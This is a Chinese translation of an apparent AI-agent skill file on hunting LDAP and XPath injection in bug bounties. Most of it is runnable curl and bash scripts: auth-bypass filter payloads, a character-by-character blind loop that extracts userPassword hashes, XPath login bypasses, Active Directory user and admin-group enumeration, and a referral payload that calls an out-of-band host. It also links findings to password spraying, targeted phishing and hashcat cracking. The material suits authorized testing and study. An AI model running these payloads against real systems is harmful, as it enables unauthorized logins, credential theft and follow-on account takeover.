---
name: hunt-ldap
description: "Hunt LDAP Injection and XPath Injection — authentication bypass, blind char-by-char attribute exfiltration, AD user/group enumeration, XML-store XPath bypass. Covers the LDAP special-character set (* ( ) \\ NUL /), search-filter-context vs DN-injection, parenthesis-balancing, AND/OR filter logic, and {SSHA}/{CRYPT} userPassword exfil on non-AD directories. Use when target uses LDAP/AD authentication, corporate SSO with a directory backend, an address-book/people-search API, or XML-based data stores queried with XPath."
sources: hackerone_public, owasp, portswigger
report_count: 0
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-ldap/SKILL.md](../../../../skills/hunt-ldap/SKILL.md)

# HUNT-LDAP —— LDAP 注入与 XPath 注入

> 依据说明：在公开平台上，LDAP 注入很少以逐字 payload 的形式被披露
> （大多数只存在于内部渗透测试报告中）。本技能的依据来自
> **OWASP LDAP Injection Prevention / Testing Guide
> (WSTG-INPV-06)**、**PortSwigger Web Security Academy (LDAP injection)** 和
> **RFC 4515** 过滤器语法 —— 这些都是可公开验证的引用来源，而非编造的
> HackerOne ID。不要引用你无法给出链接的报告。

## 皇冠明珠目标

绕过认证的 LDAP 注入 = **Critical**。盲注式外带凭证/密钥 = **High**。仅有 AD 枚举 = Medium-High。

**最高价值的利用链：**

- **LDAP 认证绕过** —— 闭合 `uid` 过滤器并追加一个恒真的 OR，使 bind/search 在无需有效密码的情况下返回管理员条目。
- **盲注属性外带** —— 通过布尔预言（登录成功/失败、结果数量或响应长度）逐字符提取属性值。
- **userPassword 哈希外带（仅限非 AD）** —— 在 OpenLDAP/389-DS 上，`userPassword` 属性可能保存 `{SSHA}`/`{CRYPT}` 哈希，且这些哈希确实可通过查询读取。参见下文 AD 与通用 LDAP 的警告。
- **XPath 注入认证绕过** —— 针对 XML 后端认证使用 `' or '1'='1`。

---

## CRITICAL —— Active Directory 与通用 LDAP 之别

**不要**混淆这两者。它们的行为差异很大：

|                  | 通用 LDAP（OpenLDAP、389-DS、ApacheDS）                                        | Active Directory                                                                               |
| ---------------- | ------------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------------- |
| 密码属性         | `userPassword` —— 可能保存 `{SSHA}`/`{MD5}`/`{CRYPT}`，且若 ACL 允许则**可读** | `unicodePwd` —— **只写**，任何搜索都不会返回                                                   |
| 通过注入外带哈希 | 在 ACL 泄露 `userPassword` 的地方**可能**                                      | **不可能** —— LDAP 之上不存在可读的哈希属性                                                    |
| 有用的枚举属性   | `uid`、`cn`、`mail`、`userPassword`                                            | `sAMAccountName`、`userPrincipalName`、`mail`、`memberOf`、`description`（经常保存明文密钥！） |

**不要向读者声称盲注 LDAP 注入可以获取 AD 密码哈希 —— 它不能。** `unicodePwd`
是只写的。针对 AD，收益在于枚举（`sAMAccountName`、`memberOf`、
管理员误用为存储密码的 `description`/`info` 字段）和认证绕过 —— 而不是转储
哈希。哈希外带技术**只**适用于暴露 `userPassword` 的非 AD 目录。

---

## 攻击面信号

```
Corporate SSO / intranet login pages (often legacy Java/Spring/PHP)
Windows + IIS + "integrated" directory auth
/api/ldap/*  /api/directory/*  /people  /address-book  /search?dir=
"Find a colleague" / org-chart / employee-search features
XML-backed config or auth → XPath injection candidate
Error strings that confirm an LDAP backend:
  javax.naming.NameNotFoundException
  javax.naming.directory.InvalidSearchFilterException
  LDAP: error code 49 - 80090308  (AD invalid creds / bind failure)
  com.sun.jndi.ldap.*  /  System.DirectoryServices  /  ldap_search():
  "Bad search filter"  /  net.ldap (Go)  /  python-ldap SERVER_DOWN
```

---

## LDAP 过滤器语法（RFC 4515）：为什么注入可行

登录过滤器通常由字符串拼接构造：

```
(&(uid=<USERNAME>)(userPassword=<PASSWORD>))
```

`&` = AND、`|` = OR、`!` = NOT。**过滤器是前缀表示法（波兰表示法）** ——
运算符在最前面，每个子过滤器都加括号。要注入，你必须
（a）跳出当前的 `(uid=...)` 分组，（b）注入你自己的逻辑，（c）
让整体括号数量保持**平衡**，否则服务器会抛出
过滤器语法错误而不是执行。

### 特殊字符集 —— 逐个测试

这些字符在语法上有意义，安全的应用必须对它们进行转义
（RFC 4515 §3）。如果原始发送这些字符时应用回显错误或行为发生变化，
说明输入未转义 → 可注入：

| 字符 | 过滤器转义   | 为何重要                                    |
| ---- | ------------ | ------------------------------------------- |
| `*`  | `\2a`        | 通配符 —— 匹配任意值                        |
| `(`  | `\28`        | 打开一个过滤器分组                          |
| `)`  | `\29`        | 关闭一个过滤器分组                          |
| `\`  | `\5c`        | 转义字符本身                                |
| NUL  | `\00`        | 字符串终止符 —— 在 C 后端服务器中截断过滤器 |
| `/`  | (DN context) | RDN 分隔符 —— 与 DN 注入相关                |

**搜索过滤器上下文与 DN 注入**是两种不同的漏洞：

- **搜索过滤器注入**（最常见）：你的输入落在
  `(attr=VALUE)` 过滤器内部。payload 使用 `* ( ) & | !`。
- **DN 注入**：你的输入被拼接到 Distinguished Name
  （`uid=VALUE,ou=people,dc=corp`）中。这里起作用的是 `,` `=` `+` `"` `\` `<` `>` `;` 和 `/`，
  而 `*` 不是通配符。两种都要测试 —— payload 不能互相套用。

---

## 分步挖掘方法论

### 阶段 1 —— 确认 LDAP 后端（先建立基线）

```bash
# ALWAYS capture a control response first — you compare everything to this.
BASE=$(curl -s -o /dev/null -w "%{http_code}|%{size_download}|%{time_total}" \
  -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"validlookinguser","password":"wrongpass"}')
echo "BASELINE (valid-format, wrong pw): $BASE"

# Send a single unbalanced paren. A SAFE (escaping) app → identical baseline.
# An INJECTABLE app → 500 / filter-syntax error / different size.
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"test)","password":"x"}' | grep -iE \
  "naming|InvalidSearchFilter|error code 49|Bad search filter|jndi|ldap_search"
```

一个单独的 `)` 会产生语法错误/500，而括号平衡的 payload 不会，这是最干净的
LDAP 注入迹象 —— 记下来，你会需要它作为证据。

### 阶段 2 —— 认证绕过 payload（平衡你的括号）

```bash
# Target filter assumed: (&(uid=USERNAME)(userPassword=PASSWORD))
# Goal: make the uid sub-filter always-true and neutralise the password clause.

# Wildcard-everything (works when password clause is dropped by a trailing comment-like break):
#   username = *)(uid=*))(|(uid=*    password = anything
# Always-true admin (OR uid=*):
#   username = admin)(|(uid=*)       (note: leaves one extra ')' — see below)
# NUL-truncate the password clause (C-backed servers):
#   username = admin)(uid=*))%00      password = x

USERNAME_PAYLOADS=(
  'admin))(|(uid=*'        # close uid + close &, open OR uid=* — balance check below
  '*)(uid=*))(|(uid=*'     # full always-true, self-balancing classic
  'admin)(!(userPassword=ZZZ))'  # AND NOT a password that is never set → always true
  'admin*'                 # simple wildcard suffix — try first, lowest noise
)

for P in "${USERNAME_PAYLOADS[@]}"; do
  R=$(curl -s -w "|%{http_code}|%{size_download}" -X POST https://$TARGET/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":$(python3 -c 'import json,sys;print(json.dumps(sys.argv[1]))' "$P"),\"password\":\"anything\"}")
  echo "PAYLOAD: $P"
  echo "RESP:    ${R: -40}"
  echo "BASE:    $BASE   <-- compare http_code+size to rule out false positive"
  echo "---"
done
```

**括号平衡经验法则：**统计*最终*完整过滤器中的 `(` 减去 `)` 的数量，而不只是
你的 payload。如果应用在你的输入之后追加 `)(userPassword=...))`，
就留下正确数量的尾部 `)`，让最终字符串保持平衡。
不平衡的过滤器 = 语法错误 = 不是绕过（误报）。

### 阶段 3 —— 使用受控预言（oracle）的盲注外带（不是原始字节计数）

直接对 `size_download` 做差分容易受噪声影响（WAF 横幅、CSRF 令牌、时间戳、
注入字符本身的长度抖动）。使用**成对的真/假对照**，
让预言依据的是*响应本身*，而不是绝对大小。

```bash
# Oracle pair: a known-TRUE filter and a known-FALSE filter on a public attr.
# TRUE : admin)(uid=*))(|(uid=*     -> entry exists
# FALSE: admin)(uid=NONEXIST_ZZZ))(|(uid=NONEXIST_ZZZ
probe () {  # $1 = filter-tail payload -> prints normalized size
  curl -s -o /dev/null -w "%{size_download}" -X POST https://$TARGET/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$1\",\"password\":\"x\"}"
}
T=$(probe 'admin)(uid=*))(|(uid=*')
F=$(probe 'admin)(uid=NONEXIST_ZZZ))(|(uid=NONEXIST_ZZZ')
echo "TRUE-class size=$T  FALSE-class size=$F"
[ "$T" = "$F" ] && { echo "No length oracle — try a STATUS or BODY-MARKER oracle, or OOB."; exit; }

# Now extract char-by-char. The boolean test compares against $T/$F, NOT a guess.
# Filter: (&(uid=admin)(userPassword=<PREFIX><CHAR>*))  on a NON-AD directory.
PREFIX=""
for pos in $(seq 1 32); do
  for C in {a..z} {A..Z} {0..9} '$' '/' '.' '+' '=' '{' '}'; do
    S=$(probe "admin)(userPassword=${PREFIX}${C}*))(|(uid=*")
    if [ "$S" = "$T" ]; then PREFIX="${PREFIX}${C}"; echo "[$pos] -> $PREFIX"; break; fi
  done
done
echo "RECOVERED: $PREFIX"
```

盲注外带的误报防护：

- **对每个命中的字符重复 3x**并确认大小稳定 ——
  由攻击者控制的字符本身引起的长度抖动是第 1 号误报来源。
- 每一轮之后确认**假对照仍然返回假的大小**（
  应用并不是突然开始对每个请求都报错 —— WAF 拦截看起来就像命中）。
- 如果响应体长度不可靠，把预言切换到 **HTTP 状态码**、**响应体
  标记字符串**（`"Invalid credentials"` 存在/不存在）或使用重过滤器的
  **时序** —— 但必须先建立稳定的基线差值。

### 阶段 4 —— XPath 注入（XML 后端认证）

```bash
# Normal: //users/user[name/text()='ADMIN' and password/text()='PASS']
# Bypass closes the name predicate and OR-trues the whole expression.
XPATH_PAYLOADS=(
  "' or '1'='1"
  "' or ''='"
  "admin' or '1'='1' or 'a'='b"     # keeps quoting balanced
  "x'] | //user/* | //user[name()='x"  # blind: dump all user nodes (XPath has no comments)
  "*[contains(name(),'pass')]"          # node-name discovery
)
for P in "${XPATH_PAYLOADS[@]}"; do
  E=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))' "$P")
  R=$(curl -s -w "|%{http_code}|%{size_download}" -X POST https://$TARGET/api/login \
    --data-urlencode "username=$P" --data-urlencode "password=x")
  echo "$P  ->  ${R: -24}"
done
# XPath has NO comment syntax — you must keep quotes/brackets balanced, unlike SQLi.
```

### 阶段 5 —— 通过通配符进行 AD 枚举（带对照的计数预言）

```bash
# Establish that prefix='zzqx' (unlikely) returns ~0 and prefix='a' returns more.
# A directory that returns the SAME count for both is NOT leaking via wildcard.
count () { curl -s -X POST https://$TARGET/api/directory/search \
  -H "Content-Type: application/json" -d "{\"filter\":\"(sAMAccountName=$1*)\"}" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print(len(d.get("results",d.get("users",[]))))' 2>/dev/null; }
CTRL=$(count "zzqx_unlikely")
echo "control count (should be ~0): $CTRL"
for L in {a..z}; do echo "$L* -> $(count $L)  (vs control $CTRL)"; done
# Then pivot to memberOf / description for privileged accounts:
#   (&(sAMAccountName=*)(memberOf=*Domain Admins*))
#   (description=*pw*)   (description=*pass*)   — admins stash secrets here
```

### 阶段 6 —— 工具与 OOB 确认

```bash
# Validate the inferred filter directly if you ever get LDAP creds / a bind:
ldapsearch -x -H ldap://$AD_HOST -D "CORP\\user" -w "$PW" \
  -b "dc=corp,dc=local" "(&(objectClass=user)(sAMAccountName=admin*))" sAMAccountName memberOf

# Burp: Intruder over the char set for blind exfil; the Web Security Academy
# "Blind LDAP injection" labs mirror the Phase-3 oracle exactly.
# OOB (rare but decisive): some JNDI/LDAP stacks resolve a referral. If you can
# inject a referral/URL the server dereferences, point it at Collaborator:
#   (uid=*))(referral=ldap://<COLLAB>/x)   — a DNS/LDAP hit at Collaborator
# is server-side proof with zero ambiguity. Treat any Collaborator interaction
# as the gold-standard confirmation for otherwise-blind cases.
```

---

## 利用链表

| LDAP 发现项                              | 链接到                                                                                                                                                | 影响              |
| ---------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------- |
| 认证绕过（恒真过滤器）                   | 以第一个目录条目进入管理/SSO 面板                                                                                                                     | Critical          |
| AD 枚举（`sAMAccountName`）              | 用户名列表 → 密码喷洒 / 撞库                                                                                                                          | 大规模 ATO 风险   |
| `memberOf` 枚举                          | 识别 Domain Admins → 定向钓鱼/喷洒                                                                                                                    | 定向攻陷          |
| 读取 `description`/`info` 字段           | 管理员存放在此的明文凭证                                                                                                                              | 凭证直接泄露      |
| 盲注外带 `userPassword`**（仅限非 AD）** | `{SSHA}`（加盐 SHA-1）→ hashcat `-m 111`（`{SSHA256}`=1411，`{SSHA512}`=1711）；`{CRYPT}` → 模式取决于 `$id$` 前缀（`$1$`=500，`$6$`=1800）→ 离线破解 | High              |
| LDAP referral → Collaborator             | 服务端请求 / 可达内部目录                                                                                                                             | SSRF 类，确认盲注 |

> AD 没有可读的密码属性 —— 不要把 "提取 AD 哈希" 列为利用链。
> 针对 AD，凭证方面的收益来自 `description`/`info` 的误用，或来自枚举出的
> 用户名用于喷洒，绝不会来自 `unicodePwd`。

---

## 验证 —— 上报前排除误报

只有排除了语法错误、WAF 拦截和长度抖动这几种解释之后，
"绕过"或"命中"才成立。

- [ ] **认证绕过：**恒真 payload 返回**有效的已认证会话**（会话 Cookie + 可访问登录后的资源），且同一请求去掉一个括号后返回**过滤器语法错误** —— 证明过滤器被解析并执行了，而不是应用对任何输入都敞开。
- [ ] **阴性对照：**结构等价但逻辑为假的 payload（`)(uid=NONEXISTENT_ZZZ)`）返回**失败**响应。如果真类和假类都"成功"，你发现的是一个损坏的端点，而不是 LDAP 注入。
- [ ] **盲注外带：**每个恢复出的字符重复 3x且大小稳定；轮与轮之间假对照仍然读出假；恢复出的值通过直接查询或使用它的认证绕过 payload 验证。
- [ ] **XPath：**引号/括号保持平衡（没有 500），且绕过确实登录进了真实的账户上下文 —— 而不只是换了一个错误页面。
- [ ] **尽可能使用 OOB：**来自 referral payload 的 Collaborator DNS/LDAP 交互对盲注情况具有决定性 —— 优先于仅凭长度的推断。
- [ ] **AD 声明纪律：**如果你说是 "AD"，那你枚举了 AD 特有的属性（`sAMAccountName`/`memberOf`）；绝不要声称实现了 AD 哈希外带。

**严重等级：**

- 认证绕过落在管理员/特权目录条目上：**Critical**
- `userPassword` 哈希外带（非 AD）或读取 `description` 字段凭证：**High**
- 仅有 AD 用户/组枚举：**Medium-High**
- 盲注布尔预言已确认但无法触达有用的属性：**Medium**
